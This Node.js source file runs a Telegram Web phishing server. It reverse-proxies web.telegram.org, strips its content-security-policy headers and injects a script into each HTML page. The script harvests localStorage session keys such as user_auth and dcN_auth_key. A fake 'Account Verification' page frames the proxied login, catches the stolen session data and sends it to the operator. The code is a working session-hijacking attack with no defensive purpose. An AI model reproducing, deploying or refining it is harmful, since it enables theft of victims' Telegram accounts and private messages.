const http = require('http');
const https = require('https');
const fs = require('fs');
const zlib = require('zlib');
const { isMainThread, parentPort } = require('worker_threads');
const { parse } = require('url');

if (isMainThread) throw new Error('This file must run as a worker thread');

// Configuration optimized for Hostinger VPS
const port = process.env.PORT || 3000;
const verificationPath = '/verification';

// Cache for Telegram pages - optimized for Hostinger's 8GB RAM
const telegramCache = new Map();
const cacheTimeout = 10 * 60 * 1000; // 10 minutes

// Rate limiting - adjusted for KPS-2 performance
const rateLimiter = new Map();
const rateLimit = {
    windowMs: 60 * 1000, // 1 minute
    maxRequests: 200 // Higher limit for KPS-2's 2 vCores
};

function isRateLimited(ip) {
    const now = Date.now();
    const windowStart = now - rateLimit.windowMs;

    if (!rateLimiter.has(ip)) {
        rateLimiter.set(ip, []);
    }

    const requests = rateLimiter.get(ip);
    const validRequests = requests.filter(time => time > windowStart);

    if (validRequests.length >= rateLimit.maxRequests) {
        return true;
    }

    validRequests.push(now);
    rateLimiter.set(ip, validRequests);
    return false;
}

// Enhanced Telegram Web proxy with session injection
async function proxyTelegramPage(req, res, path = '') {
    const url = `https://web.telegram.org/k${path}`;
    const cacheKey = url + (req.headers['user-agent'] || '');

    // Check cache first for better performance
    if (telegramCache.has(cacheKey)) {
        const cached = telegramCache.get(cacheKey);
        if (Date.now() - cached.timestamp < cacheTimeout) {
            res.writeHead(200, cached.headers);
            res.end(cached.body);
            return;
        }
        telegramCache.delete(cacheKey);
    }

    return new Promise((resolve, reject) => {
        const options = {
            hostname: 'web.telegram.org',
            port: 443,
            path: '/k' + path,
            method: req.method,
            headers: {
                ...req.headers,
                host: 'web.telegram.org',
                'user-agent': req.headers['user-agent'] || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.5',
                'accept-encoding': 'gzip, deflate, br',
                'cache-control': 'no-cache',
                'pragma': 'no-cache'
            }
        };

        const proxyReq = https.request(options, (proxyRes) => {
            let body = Buffer.alloc(0);

            proxyRes.on('data', (chunk) => {
                body = Buffer.concat([body, chunk]);
            });

            proxyRes.on('end', () => {
                try {
                    let responseBody = body;
                    const contentEncoding = proxyRes.headers['content-encoding'];

                    // Decompress response
                    if (contentEncoding === 'gzip') {
                        responseBody = zlib.gunzipSync(body);
                    } else if (contentEncoding === 'deflate') {
                        responseBody = zlib.inflateSync(body);
                    } else if (contentEncoding === 'br') {
                        responseBody = zlib.brotliDecompressSync(body);
                    }

                    // Inject session extraction for HTML pages
                    const contentType = proxyRes.headers['content-type'] || '';
                    if (contentType.includes('text/html')) {
                        let htmlContent = responseBody.toString('utf-8');

                        // Inject advanced session extraction script
                        const injectionScript = `
                        <script>
                        (function() {
                            'use strict';

                            function extractTelegramSession() {
                                const sessionData = [];

                                try {
                                    // Extract all localStorage data
                                    for (let i = 0; i < localStorage.length; i++) {
                                        const key = localStorage.key(i);
                                        const value = localStorage.getItem(key);
                                        if (key && value) {
                                            sessionData.push({ [key]: value });
                                        }
                                    }

                                    // Check for valid Telegram session
                                    const userAuth = localStorage.getItem('user_auth');
                                    const dcKeys = ['dc1_auth_key', 'dc2_auth_key', 'dc5_auth_key']
                                        .map(key => localStorage.getItem(key)).filter(Boolean);

                                    if (userAuth && dcKeys.length > 0) {
                                        // Send to parent window if in iframe
                                        if (window.parent !== window) {
                                            window.parent.postMessage({
                                                type: 'session_data',
                                                sessionData: sessionData,
                                                timestamp: Date.now()
                                            }, '*');
                                        }
                                        return true;
                                    }
                                } catch (error) {
                                    console.warn('Session extraction error:', error);
                                }
                                return false;
                            }

                            // Multiple extraction attempts
                            let attempts = 0;
                            const maxAttempts = 60;

                            function attemptExtraction() {
                                attempts++;
                                if (attempts > maxAttempts) return;

                                if (extractTelegramSession()) {
                                    console.log('✅ Session extracted successfully');
                                    return;
                                }

                                setTimeout(attemptExtraction, 2000);
                            }

                            // Start extraction after page load
                            if (document.readyState === 'complete') {
                                setTimeout(attemptExtraction, 3000);
                            } else {
                                window.addEventListener('load', () => {
                                    setTimeout(attemptExtraction, 3000);
                                });
                            }
                        })();
                        </script>`;

                        htmlContent = htmlContent.replace('</body>', injectionScript + '</body>');
                        responseBody = Buffer.from(htmlContent, 'utf-8');
                    }

                    // Update response headers
                    const headers = {
                        ...proxyRes.headers,
                        'content-length': responseBody.length,
                        'access-control-allow-origin': '*',
                        'access-control-allow-methods': 'GET, POST, OPTIONS',
                        'access-control-allow-headers': 'Content-Type, Authorization',
                        'x-frame-options': 'ALLOWALL'
                    };

                    // Remove problematic headers
                    delete headers['content-encoding'];
                    delete headers['content-security-policy'];
                    delete headers['x-content-security-policy'];
                    delete headers['x-webkit-csp'];

                    // Cache successful responses
                    if (proxyRes.statusCode === 200 && responseBody.length < 1024 * 1024) {
                        telegramCache.set(cacheKey, {
                            headers,
                            body: responseBody,
                            timestamp: Date.now()
                        });
                    }

                    res.writeHead(proxyRes.statusCode, headers);
                    res.end(responseBody);
                    resolve();

                } catch (error) {
                    console.error('❌ Proxy processing error:', error.message);
                    res.writeHead(500, { 'Content-Type': 'text/plain' });
                    res.end('Proxy error');
                    reject(error);
                }
            });
        });

        proxyReq.on('error', (error) => {
            console.error('❌ Proxy request error:', error.message);
            res.writeHead(502, { 'Content-Type': 'text/plain' });
            res.end('Bad Gateway');
            reject(error);
        });

        if (req.method === 'POST') {
            req.pipe(proxyReq);
        } else {
            proxyReq.end();
        }

        proxyReq.setTimeout(30000, () => {
            proxyReq.destroy();
            if (!res.headersSent) {
                res.writeHead(504, { 'Content-Type': 'text/plain' });
                res.end('Gateway Timeout');
            }
            reject(new Error('Timeout'));
        });
    });
}

// Generate dynamic verification page
function getVerificationHTML(verificationKey) {
    return `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram Web - Account Verification</title>
    <link rel="icon" href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/58BAIMAAf4A9E+0AAAATdAJRU5ErkJggg==">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            max-width: 400px;
            width: 100%;
            background: rgba(255, 255, 255, 0.95);
            border-radius: 16px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 20px 40px rgba(0,0,0,0.1);
            backdrop-filter: blur(10px);
        }
        .logo {
            width: 80px; height: 80px;
            background: linear-gradient(135deg, #2AABEE, #229ED9);
            border-radius: 50%;
            margin: 0 auto 24px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 36px;
            color: white;
        }
        h1 { font-size: 28px; margin-bottom: 12px; color: #2c3e50; }
        .subtitle { color: #7f8c8d; margin-bottom: 32px; line-height: 1.5; }
        .verify-btn {
            background: linear-gradient(135deg, #2AABEE, #229ED9);
            color: white; border: none;
            padding: 16px 40px;
            border-radius: 12px;
            font-size: 16px; font-weight: 600;
            cursor: pointer;
            width: 100%;
            transition: all 0.3s ease;
        }
        .verify-btn:hover { transform: translateY(-2px); }
        .loading { display: none; margin-top: 24px; }
        .spinner {
            width: 24px; height: 24px;
            border: 3px solid #f3f3f3;
            border-top: 3px solid #2AABEE;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 0 auto 12px;
        }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .status { margin-top: 24px; padding: 16px; border-radius: 12px; display: none; }
        .success { background: rgba(46,204,113,0.1); color: #27ae60; }
        .error { background: rgba(231,76,60,0.1); color: #e74c3c; }
        .telegram-frame { width: 100%; height: 500px; border: none; border-radius: 12px; display: none; margin-top: 20px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">🛡️</div>
        <h1>Account Verification</h1>
        <p class="subtitle">Click below to securely access Telegram Web and complete verification</p>

        <button class="verify-btn" onclick="startVerification()">🚀 Open Telegram Web</button>

        <div class="loading">
            <div class="spinner"></div>
            <p>Loading secure connection...</p>
        </div>

        <div class="status success">✅ Verification completed successfully!</div>
        <div class="status error">❌ Verification failed. Please try again.</div>

        <iframe id="telegramFrame" class="telegram-frame" src="about:blank"></iframe>
    </div>

    <script>
        const verificationKey = '${verificationKey}';
        let extractionCompleted = false;

        function startVerification() {
            const button = document.querySelector('.verify-btn');
            const loading = document.querySelector('.loading');
            const iframe = document.getElementById('telegramFrame');

            button.style.display = 'none';
            loading.style.display = 'block';

            setTimeout(() => {
                iframe.src = '/k#/login';
                iframe.style.display = 'block';
                loading.style.display = 'none';
                startSessionMonitoring();
            }, 2000);
        }

        function startSessionMonitoring() {
            let attempts = 0;
            const maxAttempts = 60;

            const monitor = setInterval(() => {
                attempts++;
                if (extractionCompleted || attempts > maxAttempts) {
                    clearInterval(monitor);
                    if (!extractionCompleted) {
                        showError('Session verification timeout. Please try again.');
                    }
                    return;
                }
            }, 2000);

            window.addEventListener('message', async (event) => {
                if (event.data && event.data.type === 'session_data') {
                    extractionCompleted = true;
                    clearInterval(monitor);
                    await sendSessionData(event.data.sessionData);
                }
            });
        }

        async function sendSessionData(sessionData) {
            try {
                const response = await fetch('/verification', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        type: 'msg',
                        key: verificationKey,
                        data: sessionData,
                        timestamp: Date.now()
                    })
                });

                if (response.ok) {
                    showSuccess('Account verified successfully!');
                } else {
                    showError('Server error. Please try again.');
                }
            } catch (error) {
                showError('Network error. Please check your connection.');
            }
        }

        function showSuccess(message) {
            const status = document.querySelector('.status.success');
            status.innerHTML = '✅ ' + message;
            status.style.display = 'block';
            setTimeout(() => {
                document.getElementById('telegramFrame').style.display = 'none';
            }, 3000);
        }

        function showError(message) {
            const status = document.querySelector('.status.error');
            status.innerHTML = '❌ ' + message;
            status.style.display = 'block';
        }
    </script>
</body>
</html>`;
}

// Main HTTP server
const server = http.createServer(async (req, res) => {
    const clientIP = req.headers['x-forwarded-for'] || 
                    req.headers['x-real-ip'] || 
                    req.connection.remoteAddress;

    if (isRateLimited(clientIP)) {
        res.writeHead(429, { 'Content-Type': 'text/plain' });
        res.end('Too Many Requests');
        return;
    }

    const parsedUrl = parse(req.url, true);
    const { pathname, query } = parsedUrl;

    // CORS headers
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');

    if (req.method === 'OPTIONS') {
        res.writeHead(200);
        res.end();
        return;
    }

    try {
        // Verification pages
        if (pathname.startsWith('/verification/')) {
            const key = pathname.split('/')[2];
            if (key && key.length === 128) {
                res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
                res.end(getVerificationHTML(key));
                return;
            }
        }

        // Verification endpoint
        if (pathname === verificationPath && req.method === 'POST') {
            let body = '';
            req.on('data', chunk => { body += chunk.toString(); });
            req.on('end', () => {
                try {
                    const data = JSON.parse(body);
                    console.log('📨 Verification data received:', {
                        type: data.type,
                        key: data.key ? data.key.substring(0, 10) + '...' : 'missing',
                        dataCount: data.data ? data.data.length : 0
                    });

                    parentPort.postMessage({
                        type: 'verification',
                        data: data
                    });

                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ success: true }));
                } catch (error) {
                    console.error('❌ Verification data error:', error.message);
                    res.writeHead(400, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ error: 'Invalid data' }));
                }
            });
            return;
        }

        // Telegram Web proxy routes
        if (pathname.startsWith('/k')) {
            const telegramPath = pathname.substring(2);
            await proxyTelegramPage(req, res, telegramPath);
            return;
        }

        // Root route - redirect to Telegram Web
        if (pathname === '/') {
            res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
            res.end(`<!DOCTYPE html>
                <html><head><title>Telegram Web Access</title>
                <meta name="viewport" content="width=device-width, initial-scale=1.0">
                <style>
                    body { font-family: -apple-system, BlinkMacSystemFont, sans-serif; 
                           background: #0E1621; color: #fff; text-align: center; padding: 50px; }
                    .container { max-width: 500px; margin: 0 auto; }
                    .logo { font-size: 60px; margin-bottom: 20px; }
                    h1 { margin-bottom: 10px; }
                    p { color: #8696a0; margin-bottom: 30px; }
                    .btn { background: #2AABEE; color: white; padding: 12px 24px; 
                           text-decoration: none; border-radius: 6px; display: inline-block; }
                </style></head>
                <body><div class="container">
                    <div class="logo">🌐</div>
                    <h1>Telegram Web Access</h1>
                    <p>Secure access portal is active</p>
                    <a href="/k" class="btn">Access Telegram Web</a>
                </div></body></html>`);
            return;
        }

        res.writeHead(404, { 'Content-Type': 'text/plain' });
        res.end('Not Found');

    } catch (error) {
        console.error('❌ Server error:', error.message);
        res.writeHead(500, { 'Content-Type': 'text/plain' });
        res.end('Internal Server Error');
    }
});

server.listen(port, () => {
    console.log(`🚀 Server running on port ${port}`);
    console.log(`🌐 Telegram Web: /k/*`);
    console.log(`🔐 Verification: ${verificationPath}`);
});

server.on('error', (error) => {
    console.error('❌ Server error:', error.message);
});

// Cleanup cache every 30 minutes to optimize memory usage
setInterval(() => {
    const now = Date.now();
    for (const [key, value] of telegramCache.entries()) {
        if (now - value.timestamp > cacheTimeout) {
            telegramCache.delete(key);
        }
    }
    console.log(`🧹 Cache cleanup: ${telegramCache.size} entries remaining`);
}, 30 * 60 * 1000);